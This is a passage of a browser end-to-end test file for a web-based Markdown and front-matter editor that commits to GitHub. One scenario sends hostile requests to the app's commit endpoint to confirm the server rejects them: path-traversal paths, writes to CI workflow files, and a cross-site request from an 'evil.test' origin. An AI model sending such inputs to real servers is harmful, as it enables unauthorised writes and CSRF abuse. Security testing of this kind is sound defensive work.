// Browser tests of the whole flow, in the installed Chrome. Each scenario has its own fake
// GitHub and browser session, and they run side by side against the production build.
//   npm run test:e2e            all scenarios
//   npm run test:e2e -- save    only scenarios with "save" in their name; "a|b" for either

import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { chromium } from 'playwright-core';
import { createGitHub, serve } from './fake-github.mjs';
import { startApp } from '../../scripts/app.mjs';
import { onlySeen } from './seen.mjs';
import { bigSite, files, newSite } from './site.mjs';

const OUT = new URL('./output/', import.meta.url).pathname;
mkdirSync(OUT, { recursive: true });
const LOAF = 'content/journal/country-loaf.md';
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');

const lines = (a, b) => {
  const [x, y] = [String(a).split('\n'), String(b).split('\n')];
  return { gone: x.filter((l) => !y.includes(l)), added: y.filter((l) => !x.includes(l)) };
};
const today = () => new Date().toISOString().slice(0, 10);

const openLoaf = async ({ page }) => {
  await page.getByRole('button', { name: /Our country loaf/ }).click();
  await page.getByLabel('Title *').waitFor();
};
const save = async ({ page }) => {
  await page.getByRole('button', { name: 'Publish…' }).click();
  await page.getByRole('button', { name: 'Publish to main' }).click();
};
const saved = ({ page }) => page.getByRole('status').filter({ hasText: /^(Saved|Published to)/ }).waitFor();
const saveDraft = async ({ page }) => {
  await page.getByRole('button', { name: 'Save draft' }).click();
  await page.getByRole('status').filter({ hasText: /^Draft saved/ }).waitFor();
};
const reopen = async ({ page }) => {
  await page.reload();
  await page.getByLabel('Title *').waitFor();
};
const paste = ({ page }, names) =>
  page.evaluate(([b64, all]) => {
    const data = new DataTransfer();
    all.forEach((n) => data.items.add(new File([Uint8Array.from(atob(b64), (c) => c.charCodeAt(0))], n, { type: 'image/png' })));
    document.querySelector('.tab-page:not([hidden]) .cm-content').dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
  }, [PNG.toString('base64'), names]);
const append = async ({ page }, text) => {
  await page.locator('.cm-content').click();
  await page.keyboard.press('ControlOrMeta+End');
  await page.keyboard.type(text);
};

const tab = async ({ page }, name) => {
  // In a narrow window it is behind a button.
  const menu = page.getByRole('button', { name: 'Menu', exact: true });
  if (await menu.isVisible()) {
    await menu.click();
  }
  await page.getByRole('navigation', { name: 'Main' }).getByRole('button', { name }).click();
};
/** What is not in the header of a page itself. */
const more = async ({ page }, name) => {
  await page.locator('.tab-page:not([hidden]) .page-more > summary').click();
  await page.locator('.tab-page:not([hidden]) .page-more').getByRole('button', { name }).click();
};
const view = ({ page }, name) => page.locator('.tab-page:not([hidden])').getByRole('group', { name: 'View' }).getByRole('button', { name, exact: true }).click();
/** Next to the text: how it reads, or the site itself. */
const preview = async (t, name) => {
  await view(t, 'With preview');
  const which = t.page.getByRole('group', { name: 'Preview' }).getByRole('button', { name });
  if (await which.count()) {
    await which.click();
  }
};
/** The list without anything left from before, with its filters in sight. */
const filters = ({ page }) => page.getByRole('button', { name: 'Filter and sort' }).click();
const details = async ({ page }) => {
  const button = page.getByRole('button', { name: 'Details', exact: true });
  if ((await button.getAttribute('aria-expanded')) !== 'true') {
    await button.click();
  }
};
const part = ({ page }, name) => page.getByRole('navigation', { name: 'Part of the settings' }).getByRole('button', { name }).click();
/** The site as it is on GitHub now, and not as this browser remembers it. */
const checked = ({ page }) => page.waitForFunction(() => document.querySelector('.sidebar') && !document.querySelector('.checking'));
const openFolder = ({ page }, name) => page.getByRole('list', { name: 'Folders' }).getByRole('button', { name }).click();
const status = ({ page }, name) => page.getByRole('group', { name: 'Status' }).getByRole('button', { name }).click();
/** The titles in the list, in order. */
const titles = ({ page }) => page.locator('.pages .page-title').allInnerTexts();
const posts = (from, to) => Array.from({ length: from - to + 1 }, (_, i) => `Post number ${from - i}`);
const openBig = async ({ page }) => {
  await page.goto(new URL('/app?repo=demo/big-site&view=content', page.url()).href);
  await page.getByRole('button', { name: 'Cards', exact: true }).click();
  await page.locator('.pages li').first().waitFor();
};
const site = (page) => page.frameLocator('iframe[title="Your site"]');
/** Start the site through the same requests the button makes, and wait until it runs. */
const start = async (t) => {
  await tab(t, 'Preview');
  await t.page.getByRole('button', { name: 'Start the site' }).click();
  await t.page.locator('iframe').waitFor({ timeout: 20000 });
  await tab(t, 'Pages');
};
const script = async ({ page }, name) => {
  await more({ page }, name);
};

const scenarios = {
  async 'local recovery: restore a new page with an upload, then discard it'(t) {
    const { page, github } = t;
    await page.getByRole('button', { name: 'New page' }).click();
    await page.getByLabel('What is it called?').fill('Fresh soup');
    await page.getByRole('dialog').getByRole('button', { name: 'Start writing' }).click();
    await append(t, 'Lunch.');
    await paste(t, ['soup.png']);
    await page.getByRole('button', { name: 'Plain image' }).click();
    await page.getByRole('button', { name: 'Insert', exact: true }).click();
    await page.getByText('Saved on this device').waitFor();
    page.once('dialog', (d) => d.accept());
    await page.reload();
    await page.getByRole('button', { name: 'Restore local edits' }).click();
    await preview(t, 'How it reads');
    assert.equal(await page.locator('.preview img').evaluate((img) => img.decode().then(() => img.naturalWidth)), 1);
    page.once('dialog', (d) => d.accept());
    await more(t, /^Throw away/);
    await page.getByRole('button', { name: 'New page' }).waitFor();
    await page.reload();
    await checked(t);
    assert.equal(await page.getByText('Restore local edits').count(), 0);
    assert.deepEqual(github.drafts(), []);
  },

  async 'local recovery: restore unsaved text and fields after a failed save'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Still here');
    await append(t, 'Local only.');
    await page.getByText('Saved on this device').waitFor();
    github.denyCreateRef = true;
    await page.getByRole('button', { name: 'Save draft' }).click();
    await page.getByRole('alert').filter({ hasText: 'GitHub denied' }).waitFor();
    page.once('dialog', (dialog) => dialog.accept());
    await page.reload();
    await page.getByRole('button', { name: 'Restore local edits' }).click();
    await page.locator('.cm-content').getByText('Local only.').waitFor();
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Still here');
    assert.deepEqual(github.drafts(), []);
    github.denyCreateRef = false;
    await saveDraft(t);
    await reopen(t);
    await checked(t);
    assert.equal(await page.getByText('Restore local edits').count(), 0);
  },

  async 'Markdown links to another page heading and the current document'(t) {
    const { page, github } = t;
    github.push('content/pages/about.md', '---\ntitle: About the bakery\n---\n\n## Opening hours\n\n## Opening hours');
    await openLoaf(t);
    await page.locator('.cm-content').click();
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.insertText('# Our bread\n\n');
    await page.getByRole('button', { name: 'Link', exact: true }).click();
    const dialog = page.getByRole('dialog', { name: 'Insert link' });
    await dialog.getByLabel('Search pages').fill('bakery');
    await dialog.getByRole('button', { name: /About the bakery/ }).click();
    await dialog.getByLabel('Link to heading').selectOption('#opening-hours-1');
    await dialog.getByRole('button', { name: 'Insert link' }).click();
    await page.locator('.cm-content').getByText('[About the bakery](/journal/about#opening-hours-1)').waitFor();
    await page.keyboard.press('ControlOrMeta+k');
    await dialog.getByLabel('Link to heading').selectOption('#our-bread');
    await dialog.getByRole('button', { name: 'Insert link' }).click();
    await page.locator('.cm-content').getByText('[Our bread](#our-bread)').waitFor();
  },

  async 'Markdown outline, focus mode and reading time'(t) {
    const { page } = t;
    await openLoaf(t);
    await page.locator('.cm-content').click();
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.insertText(`# Start\n\n${'One two\n\n'.repeat(100)}## End\n\n\`\`\`\n# Not a heading\n\`\`\``);
    await page.getByText('202 words · 2 min read').waitFor();
    const outline = page.getByLabel('Jump to a heading');
    assert.equal(await outline.locator('option').count(), 3);
    await view(t, 'Focus');
    assert.equal(await page.locator('.fields').isVisible(), false);
    assert.equal(await page.locator('.header').isVisible(), false);
    await outline.selectOption('0');
    await page.keyboard.type('Here ');
    await page.locator('.cm-content').getByText('Here # Start').waitFor();
    await page.keyboard.press('Escape');
    assert.equal(await page.locator('.fields').isVisible(), true);
  },

  async 'Markdown controls stay visible while scrolling long pages'(t) {
    const { page } = t;
    await openLoaf(t);
    await page.locator('.cm-content').click();
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.insertText('A paragraph.\n\n'.repeat(100));
    for (const width of [1280, 390]) {
      await page.setViewportSize({ width, height: 800 });
      await page.locator('.markdown').evaluate((el) => window.scrollTo(0, el.getBoundingClientRect().bottom + scrollY - innerHeight));
      await page.getByRole('button', { name: 'Bold', exact: true }).click({ trial: true });
      const top = await page.locator('.markdown-head').evaluate((el) => el.getBoundingClientRect().top);
      const bottom = await page.locator(width > 1100 ? '.editor-head' : '.header').evaluate((el) => el.getBoundingClientRect().bottom);
      assert.ok(Math.abs(top - bottom) < 1, `${top} vs ${bottom}`);
    }
  },

  async 'Markdown formatting buttons and shortcuts'(t) {
    await openLoaf(t);
    const { page } = t;
    const text = page.locator('.cm-content');
    await text.click();
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.type('Loaf');
    await page.getByLabel('Headings').click();
    await page.getByRole('button', { name: 'Heading 1', exact: true }).click();
    assert.equal(await text.innerText(), '# Loaf');
    for (const level of [2, 3, 4]) {
      await page.keyboard.press(`ControlOrMeta+Alt+${level}`);
      assert.equal(await text.innerText(), `${'#'.repeat(level)} Loaf`);
    }
    await page.getByLabel('Headings').click();
    await page.getByRole('button', { name: 'Heading 4', exact: true }).click();
    for (const [key, prefix] of [['8', '- '], ['.', '> ']]) {
      await page.keyboard.press(`ControlOrMeta+Shift+${key}`);
      assert.equal(await text.innerText(), `${prefix}Loaf`);
      await page.keyboard.press(`ControlOrMeta+Shift+${key}`);
    }
    await page.keyboard.press('ControlOrMeta+a');
    for (const [key, mark] of [['b', '**'], ['i', '_'], ['e', '`']]) {
      await page.keyboard.press(`ControlOrMeta+${key}`);
      assert.equal(await text.innerText(), `${mark}Loaf${mark}`);
      await page.keyboard.press(`ControlOrMeta+${key}`);
      assert.equal(await text.innerText(), 'Loaf');
    }
    await page.keyboard.press('ControlOrMeta+k');
    await page.getByLabel('URL', { exact: true }).fill('/bread');
    await page.keyboard.press('Enter');
    await text.getByText('[Loaf](/bread)').waitFor();
  },

  async 'edit fields and text, one commit with only those lines'(t) {
    await openLoaf(t);
    await t.page.screenshot({ path: `${OUT}editor.png` });
    await t.page.getByLabel('Title *').fill('Our loaf: step by step');
    await t.page.getByRole('spinbutton', { name: 'Baking time' }).fill('50');
    await t.page.getByRole('switch', { name: 'Draft' }).check();
    await append(t, '\nEnjoy.');
    await save(t);
    await saved(t);
    const [commit, first] = t.github.history();
    assert.equal(commit.message, 'Update “Our loaf: step by step”');
    assert.deepEqual(commit.files, [LOAF]);
    assert.equal(first.message, 'Initial commit');
    assert.deepEqual(lines(files[LOAF], t.github.read(LOAF)), {
      gone: ['title: "Our country loaf, step by step"', 'lastmod: 2026-11-18', 'draft: false', 'minutes: 45'],
      added: ['title: "Our loaf: step by step"', `lastmod: ${today()}`, 'draft: true', 'minutes: 50', 'Enjoy.'],
    });
    // The list shows the saved version, and saving again builds on it.
    await t.page.getByRole('button', { name: 'Pages', exact: true }).click();
    await t.page.getByRole('button', { name: /Our loaf: step by step/ }).click();
    await t.page.getByLabel('Title *').fill('Second');
    await save(t);
    await saved(t);
    assert.equal(t.github.history().length, 3);
  },

  async 'nothing to save until something changed, and undoing a change counts'(t) {
    await openLoaf(t);
    const button = t.page.getByRole('button', { name: 'Publish…' });
    assert.equal(await button.isDisabled(), true);
    await t.page.getByLabel('Title *').fill('x');
    assert.equal(await button.isEnabled(), true);
    await t.page.getByLabel('Title *').fill('Our country loaf, step by step');
    assert.equal(await button.isDisabled(), true);
  },

  async 'upload a cover and paste an image into the text'(t) {
    await openLoaf(t);
    await t.page.getByRole('button', { name: 'Replace' }).click();
    await t.page.getByRole('dialog').getByText('loaf.svg').waitFor();
    await t.page.waitForTimeout(300);
    await t.page.screenshot({ path: `${OUT}images.png` });
    await t.page.locator('input[type=file]').setInputFiles({ name: 'New Cover (1).png', mimeType: 'image/png', buffer: PNG });
    await t.page.locator('.images figcaption').filter({ hasText: '/images/New-Cover-1.png' }).waitFor();
    await t.page.locator('.cm-content').click();
    await t.page.keyboard.press('ControlOrMeta+End');
    await paste(t, ['image.png']);
    await t.page.getByRole('button', { name: 'Plain image' }).click();
    await t.page.getByRole('button', { name: 'Insert', exact: true }).click();
    await t.page.locator('.cm-content').getByText('![](/images/image.png)').waitFor();
    // Shown before they exist on GitHub.
    const width = await t.page.locator('.images img').evaluate((i) => i.decode().then(() => i.naturalWidth));
    assert.equal(width, 1);
    await save(t);
    await saved(t);
    assert.deepEqual(t.github.history()[0].files.sort(), [LOAF, 'public/images/New-Cover-1.png', 'public/images/image.png']);
    assert.deepEqual(t.github.read('public/images/image.png'), PNG);
    assert.match(String(t.github.read(LOAF)), /^cover: \/images\/New-Cover-1\.png$/m);
    // And served from GitHub afterwards.
    assert.match(await t.page.locator('.images img').getAttribute('src'), /^\/api\/asset/);
    assert.equal(await t.page.locator('.images img').evaluate((i) => i.decode().then(() => i.naturalWidth)), 1);
  },

  async 'fields: generate and update a slug from the current title and page template'(t) {
    const { page, github } = t;
    github.push('frontmatter.json', JSON.stringify({
      'frontMatter.content.pageFolders': [{ path: '[[workspace]]/content/journal' }],
      'frontMatter.file.slugSeparator': '_',
      'frontMatter.taxonomy.slugPrefix': '/posts/',
      'frontMatter.taxonomy.slugSuffix': '/',
      'frontMatter.taxonomy.slugTemplate': '{{title}}',
      'frontMatter.taxonomy.contentTypes': [{
        name: 'default',
        slugTemplate: '{{fm.date|format:yyyy}}/{{seoTitle}}',
        fields: [
          { name: 'title', title: 'Title', type: 'string', required: true },
          { name: 'slug', title: 'Slug', type: 'slug' },
          { name: 'alias', title: 'Alias', type: 'string', default: '{{slug}}' },
        ],
      }],
    }));
    await page.reload();
    await checked(t);
    await openLoaf(t);
    const title = page.getByLabel('Title *');
    const slug = page.getByLabel('Slug', { exact: true });
    await page.getByText('Web address and other details').click();
    const generate = page.getByRole('button', { name: 'Generate slug' });
    await title.fill('');
    assert.ok(await generate.isDisabled());
    await title.fill('The secrets of a bakery');
    assert.ok((await generate.boundingBox()).y < (await slug.boundingBox()).y);
    await generate.click();
    assert.equal(await slug.inputValue(), '/posts/2026/secrets_bakery/');
    assert.equal(await page.getByLabel('Alias').inputValue(), '2026/secrets_bakery');
    await slug.fill('manual');
    await title.fill('Fresh bread!');
    assert.equal(await slug.inputValue(), 'manual');
    await page.getByRole('button', { name: 'Update slug' }).click();
    assert.equal(await slug.inputValue(), '/posts/2026/fresh_bread/');
    await saveDraft(t);
    assert.match(String(github.draft(LOAF)), /slug: \/posts\/2026\/fresh_bread\//);
  },

  async 'fields: tags, choices, dates, nested, conditional, read-only'(t) {
    const { page } = t;
    await openLoaf(t);
    await page.getByRole('button', { name: 'Remove rye' }).click();
    await page.locator('.tags input').fill('winter');
    await page.keyboard.press('Enter');
    await page.getByLabel('Published on').fill('2026-12-24');
    await page.getByRole('switch', { name: 'Hide from search' }).check();
    // A list of blocks has its own editor; looking at it changes nothing in the file.
    await page.getByRole('group', { name: 'Ingredients', exact: true }).waitFor();
    assert.equal(await page.getByText('This field can only be edited in VS Code').count(), 0);
    await page.getByLabel('Kind').selectOption('Story');
    assert.equal(await page.getByRole('spinbutton', { name: 'Baking time' }).count(), 0);
    await save(t);
    await saved(t);
    const { gone, added } = lines(files[LOAF], t.github.read(LOAF));
    assert.deepEqual(added, ['date: 2026-12-24', `lastmod: ${today()}`, '  - winter', 'kind: Story', '  noindex: true']);
    assert.deepEqual(gone, ['date: 2026-11-18', 'lastmod: 2026-11-18', '  - rye # a little', 'kind: Recipe', '  noindex: false']);
  },

  async 'someone else saves another field: both survive'(t) {
    await openLoaf(t);
    await t.page.getByLabel('Title *').fill('Mine');
    t.github.push(LOAF, files[LOAF].replace('minutes: 45', 'minutes: 60').replace('two days', 'three days'));
    await save(t);
    await t.page.getByText('together with changes someone else made').waitFor();
    const text = String(t.github.read(LOAF));
    assert.match(text, /title: "Mine"/);
    assert.match(text, /minutes: 60/);
    assert.match(text, /three days/);
    await t.page.locator('.cm-content').getByText('three days').waitFor();
  },

  async 'someone else saves the same field: you choose'(t) {
    await openLoaf(t);
    await t.page.getByLabel('Title *').fill('Mine');
    t.github.push(LOAF, files[LOAF].replace('Our country loaf, step by step', 'Theirs'));
    await save(t);
    await t.page.getByText('Someone else also changed “Title”.').waitFor();
    assert.match(String(t.github.read(LOAF)), /Theirs/);
    await t.page.getByRole('button', { name: 'Keep mine' }).click();
    await save(t);
    await saved(t);
    assert.match(String(t.github.read(LOAF)), /title: "Mine"/);
    assert.equal(t.github.history().length, 3);
  },

  async 'a push during the save is retried, not overwritten'(t) {
    await openLoaf(t);
    await t.page.getByLabel('Title *').fill('Mine');
    t.github.beforePatch = () => t.github.push('content/pages/about.md', 'Changed\n');
    await save(t);
    await saved(t);
    assert.equal(String(t.github.read('content/pages/about.md')), 'Changed\n');
    assert.match(String(t.github.read(LOAF)), /Mine/);
  },

  async 'an expired token is renewed, a revoked one keeps your work'(t) {
    await openLoaf(t);
    await t.page.getByLabel('Title *').fill('Renewed');
    t.github.expireTokens();
    await save(t);
    await saved(t);
    await t.page.getByLabel('Title *').fill('Kept');
    t.github.revoke();
    await save(t);
    await t.page.getByRole('link', { name: 'Sign in again in a new tab' }).waitFor();
    assert.equal(await t.page.getByLabel('Title *').inputValue(), 'Kept');
    const [tab] = await Promise.all([t.context.waitForEvent('page'), t.page.getByRole('link', { name: 'Sign in again in a new tab' }).click()]);
    await tab.waitForURL('**/app');
    await save(t);
    await saved(t);
    assert.match(String(t.github.read(LOAF)), /title: "Kept"/);
  },

  async 'two tabs with an expired token share one renewal'(t) {
    const other = onlySeen(await t.context.newPage());
    await other.goto(t.page.url());
    t.github.expireTokens();
    await Promise.all([t.page, other].map(async (p) => {
      await p.reload();
      await p.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    }));
  },

  async 'list: search, folders, unsaved marker, back button, locked formats'(t) {
    const { page } = t;
    await page.screenshot({ path: `${OUT}list.png` });
    assert.equal(await page.locator('.pages li').count(), 5);
    assert.match(await page.locator('.pages li').first().innerText(), /Our country loaf/);
    await filters(t);
    await page.getByLabel('Folder').selectOption('Pages');
    assert.equal(await page.locator('.pages li').count(), 2);
    await page.getByRole('button', { name: /Terms/ }).click();
    await page.getByText('This file has TOML front matter.').waitFor();
    await page.goBack();
    // The list is as it was.
    assert.equal(await page.locator('.pages li').count(), 2);
    await filters(t);
    await page.getByLabel('Folder').selectOption('All folders');
    await page.getByLabel('Search pages').fill('starter');
    assert.equal(await page.locator('.pages li').count(), 1);
    await page.locator('.pages li > button').click();
    await append(t, ' More.');
    await page.goBack();
    await page.locator('.pages li', { hasText: 'Unsaved' }).waitFor();
    await page.goForward();
    await page.locator('.cm-content').getByText('More.').waitFor();
    await preview(t, 'How it reads');
    await page.locator('.preview').getByText('More.').waitFor();
  },

  async 'the server refuses what the editor would never send'(t) {
    const call = (body, headers = {}) =>
      t.page.evaluate(([b, h]) => fetch('/api/commit', { method: 'POST', headers: { 'Content-Type': 'application/json', ...h }, body: JSON.stringify(b) }).then((r) => r.status), [body, headers]);
    const base = { owner: 'demo', repo: 'my-site', branch: 'main', message: 'x' };
    for (const path of ['.github/workflows/deploy.yml', 'package.json', '../x.md', 'x.js', 'public/x.svg']) {
      assert.equal(await call({ ...base, files: [{ path, baseSha: null, content: 'x' }] }), 400, path);
    }
    assert.equal(await call({ ...base, files: [{ path: LOAF, baseSha: null, content: 'x' }] }), 409, 'an existing file as new');
    assert.equal(await call({ ...base, repo: '..', files: [{ path: 'a.md', baseSha: null, content: 'x' }] }), 400);
    assert.equal(t.github.history().length, 1);
    const cookies = (await t.context.cookies()).filter((c) => c.name === 'fm_session');
    assert.equal(cookies[0].httpOnly, true);
    assert.ok(!cookies[0].value.includes('ghu_'));
    const cookie = `fm_session=${cookies[0].value}`;
    const cross = await fetch(`${t.url}/api/commit`, { method: 'POST', headers: { cookie, origin: 'https://evil.test', 'content-type': 'application/json' }, body: '{}' });
    assert.equal(cross.status, 403);
    assert.equal((await fetch(`${t.url}/api/repos`)).status, 401);
    await openLoaf(t);
    const csp = await t.page.locator('.images img').evaluate((i) => fetch(i.src).then((r) => r.headers.get('content-security-policy')));
    assert.match(csp, /default-src 'none'.*sandbox/);
  },

  async 'settings: a new Astro site is set up from its collections'(t) {
    const { page, github } = t;
    const repo = github.others['new-site'];
    await page.getByTitle('Choose another repository').click();
    await page.getByRole('button', { name: /new-site/ }).click();
    await page.getByRole('heading', { name: 'Set up new-site' }).waitFor();
    // What was found is filled in, on one page.
    await page.getByRole('heading', { name: 'We looked at your site. Is this right?' }).waitFor();
    await page.getByText('Astro was found in this repository.').waitFor();
    const folder = page.getByRole('checkbox', { name: /Guides/ });
    assert.equal(await folder.isChecked(), true);
    await page.getByText('Not possible in a form: ratings').waitFor();
    assert.equal(await page.getByRole('checkbox', { name: /Notes/ }).isChecked(), false);
    await page.screenshot({ path: `${OUT}setup.png`, fullPage: true });
    // A folder that does not exist yet can be added, and typed with a slash at the end.
    await page.getByLabel('Another folder').pressSequentially('src/content/recipes/');
    await page.getByRole('button', { name: 'Add', exact: true }).click();
    await page.getByRole('checkbox', { name: /Recipes/ }).uncheck();
    assert.equal(await page.getByLabel('Folder with images').inputValue(), 'src/assets');
    await page.getByRole('button', { name: 'Save frontmatter.json to main' }).click();
    await page.getByRole('heading', { name: 'What do you want to work on?' }).waitFor();
    await tab(t, 'Pages');
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.equal(await page.locator('.pages li').count(), 2);
    const [commit] = repo.history();
    assert.deepEqual([commit.message, commit.files], ['Set up Front Matter', ['frontmatter.json']]);
    const made = JSON.parse(repo.read('frontmatter.json'));
    assert.deepEqual(made['frontMatter.content.pageFolders'], [{ title: 'Guides', path: '[[workspace]]/src/content/guides', contentTypes: ['guides'] }]);
    assert.deepEqual(made['frontMatter.content.publicFolder'], { path: '[[workspace]]/src/assets', relative: true });
    assert.deepEqual(made['frontMatter.taxonomy.contentTypes'][0].fields.map((f) => [f.name, f.type]), [['title', 'string'], ['summary', 'string'], ['pubDate', 'datetime'], ['cover', 'image'], ['level', 'choice'], ['tags', 'tags']]);
    // And the form works, with the image from src/assets.
    await page.getByRole('button', { name: /Your first loaf/ }).click();
    await page.getByLabel('Level').selectOption('Hard');
    assert.match(await page.locator('.images img').getAttribute('src'), /^\/api\/asset/);
    await save(t);
    await saved(t);
    assert.deepEqual(lines(newSite['src/content/guides/first.md'], repo.read('src/content/guides/first.md')), { gone: ['level: Easy'], added: ['level: Hard'] });
  },

  async 'settings: change a content type, and the rest of the file stays'(t) {
    const { page, github } = t;
    await tab(t, 'Site settings');
    await part(t, 'Page types');
    await page.getByRole('region', { name: 'post' }).waitFor();
    const saveButton = page.getByRole('button', { name: 'Save…' });
    // There only when there is something to save.
    assert.equal(await saveButton.count(), 0);
    // The preview shows the form as it is now.
    const preview = page.getByRole('complementary', { name: 'Example of the form' });
    await preview.getByLabel('Description *').waitFor();
    await page.getByRole('button', { name: 'Add a field' }).last().click();
    // Only said to who wants to save it like that, and gone when it is right.
    assert.equal(await page.getByRole('group', { name: 'Problems' }).count(), 0);
    await saveButton.click();
    await page.getByText('has a field without a name').waitFor();
    assert.equal(await page.getByRole('dialog').count(), 0);
    await page.locator('.field-form').getByLabel('Title', { exact: true }).pressSequentially('Oven temperature');
    assert.equal(await page.getByLabel('Name in the page').inputValue(), 'ovenTemperature');
    await page.getByText('has a field without a name').waitFor({ state: 'detached' });
    await page.getByLabel('Type', { exact: true }).selectOption('number');
    await page.getByLabel('Highest').fill('300');
    await page.getByLabel('Show only when').selectOption('kind');
    assert.equal(await page.getByLabel('Value', { exact: true }).inputValue(), 'Recipe');
    // Only there when the kind is Recipe.
    await page.getByRole('button', { name: 'Done', exact: true }).click();
    assert.equal(await preview.getByLabel('Oven temperature').count(), 0);
    await preview.getByLabel('Kind').selectOption('Recipe');
    await preview.getByLabel('Oven temperature').waitFor();
    await page.screenshot({ path: `${OUT}settings-types.png`, fullPage: true });
    // A new choice for a field that is there.
    await page.getByRole('button', { name: /Kind kind/ }).click();
    await page.getByRole('button', { name: 'Add a choice' }).click();
    await page.getByLabel('Choice 3', { exact: true }).fill('News');
    await page.getByRole('button', { name: 'Move Description up' }).click();
    // Looking elsewhere does not lose anything.
    await tab(t, 'Media');
    await tab(t, 'Site settings');
    await saveButton.click();
    await page.getByRole('dialog').getByText('"News"').waitFor();
    await page.waitForTimeout(200);
    await page.screenshot({ path: `${OUT}settings-save.png` });
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('status').filter({ hasText: 'Saved to main' }).waitFor();
    const text = String(github.read('frontmatter.json'));
    assert.match(text, /\/\/ Shared with the VS Code extension/);
    const { gone, added } = lines(files['frontmatter.json'], text);
    assert.deepEqual(gone, ['        { "title": "Kind", "name": "kind", "type": "choice", "choices": ["Recipe", "Story"] },']);
    assert.deepEqual(added.slice(0, 1), ['        { "title": "Kind", "name": "kind", "type": "choice", "choices": ["Recipe", "Story", "News"] },']);
    assert.ok(added.length < 20, `${added.length} lines`);
    assert.deepEqual(github.history()[0].files, ['frontmatter.json']);
    // The site uses it right away.
    await tab(t, 'Pages');
    await openLoaf(t);
    await page.getByRole('spinbutton', { name: 'Oven temperature' }).fill('240');
    await save(t);
    await saved(t);
    assert.match(String(github.read(LOAF)), /^ovenTemperature: 240$/m);
  },

  async 'settings: suggestions, renaming and deleting content types'(t) {
    const { page, github } = t;
    github.push('content/pages/about.md', '---\ntitle: About\nrating: 5\nphoto: /images/loaf.svg\n---\n\nHello.');
    github.push('content/journal/typed.md', '---\ntitle: Typed\nfmContentType: post\n---\n\nHello.');
    await page.reload();
    await tab(t, 'Site settings');
    await part(t, 'Page types');
    await page.getByRole('list', { name: 'Page types' }).getByRole('button', { name: 'post' }).waitFor();
    await page.getByRole('button', { name: 'Add', exact: true }).click();
    await page.getByRole('button', { name: /Start empty/ }).click();
    assert.equal(await page.getByRole('group', { name: 'Problems' }).count(), 0);
    await page.getByLabel('Name', { exact: true }).fill('page');
    await part(t, 'Folders');
    await page.getByRole('list', { name: 'Folders' }).getByRole('button', { name: 'Pages' }).click();
    await page.getByRole('checkbox', { name: 'page' }).check();
    // Fields its pages have, that the form has not.
    await page.getByRole('button', { name: 'Page types' }).click();
    await page.getByRole('list', { name: 'Page types' }).getByRole('button', { name: 'page' }).click();
    const missing = page.getByRole('group', { name: 'Also used in these pages' });
    await missing.getByRole('button', { name: 'Rating' }).click();
    await missing.getByRole('button', { name: 'Photo' }).click();
    // Renaming follows in the folder; a page that has the name in it is pointed out.
    await page.getByRole('list', { name: 'Page types' }).getByRole('button', { name: 'post' }).click();
    await page.getByLabel('Name', { exact: true }).fill('story');
    await page.getByText('One page has “post” written in it').waitFor();
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('status').filter({ hasText: 'Saved to main' }).waitFor();
    let text = String(github.read('frontmatter.json'));
    assert.match(text, /"title": "Journal".*"contentTypes": \["story"\]/);
    assert.match(text, /"photo"/);
    await page.getByRole('button', { name: 'Delete…' }).click();
    await page.getByRole('dialog').getByText('3 pages use it').waitFor();
    await page.getByRole('dialog').getByText('It is also taken off Journal').waitFor();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    assert.equal(await page.getByRole('list', { name: 'Page types' }).getByRole('button').count(), 1);
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('dialog').waitFor({ state: 'detached' });
    text = String(github.read('frontmatter.json'));
    assert.doesNotMatch(text, /story/);
    assert.match(text, /\/\/ Shared with the VS Code extension/);
  },

  async 'settings: folders and general'(t) {
    const { page, github } = t;
    github.push('content/recipes/rye.md', '---\ntitle: Rye bread\nhours: 12\n---\n\nSlow.');
    await page.reload();
    await tab(t, 'Site settings');
    await part(t, 'Folders');
    // Found, with a content type from its pages.
    await page.getByRole('group', { name: 'Folders with pages' }).getByRole('button', { name: /content\/recipes/ }).click();
    const folder = page.getByRole('region', { name: 'Recipes' });
    assert.equal(await folder.getByRole('checkbox', { name: 'recipes' }).isChecked(), true);
    await folder.getByLabel('Title').fill('Our recipes');
    await page.getByLabel('File names start with').selectOption('none');
    await page.screenshot({ path: `${OUT}settings-folders.png`, fullPage: true });
    await tab(t, 'Site settings');
    await part(t, 'Basics');
    await page.getByLabel('Address of the site').fill('https://bakery.example');
    await page.getByRole('switch', { name: 'Fill in the date of the last change' }).uncheck();
    await page.getByLabel('Length of a title').fill('50');
    await page.screenshot({ path: `${OUT}settings-general.png`, fullPage: true });
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByLabel('What changed').fill('Add recipes');
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('status').filter({ hasText: 'Saved to main' }).waitFor();
    assert.equal(github.history()[0].message, 'Add recipes');
    const text = String(github.read('frontmatter.json'));
    for (const part of [/"title": "Our recipes"/, /"filePrefix": ""/, /"frontMatter\.website\.host": "https:\/\/bakery\.example"/, /"frontMatter\.taxonomy\.seoTitleLength": 50/, /"name": "hours"/]) {
      assert.match(text, part);
    }
    assert.match(text, /"frontMatter\.content\.autoUpdateDate": false,\n/);
    await tab(t, /^Pages/);
    await page.getByRole('button', { name: /Rye bread/ }).click();
    await page.getByRole('spinbutton', { name: 'Hours' }).waitFor();
  },

  async 'languages: turned on, and a page to translate by hand'(t) {
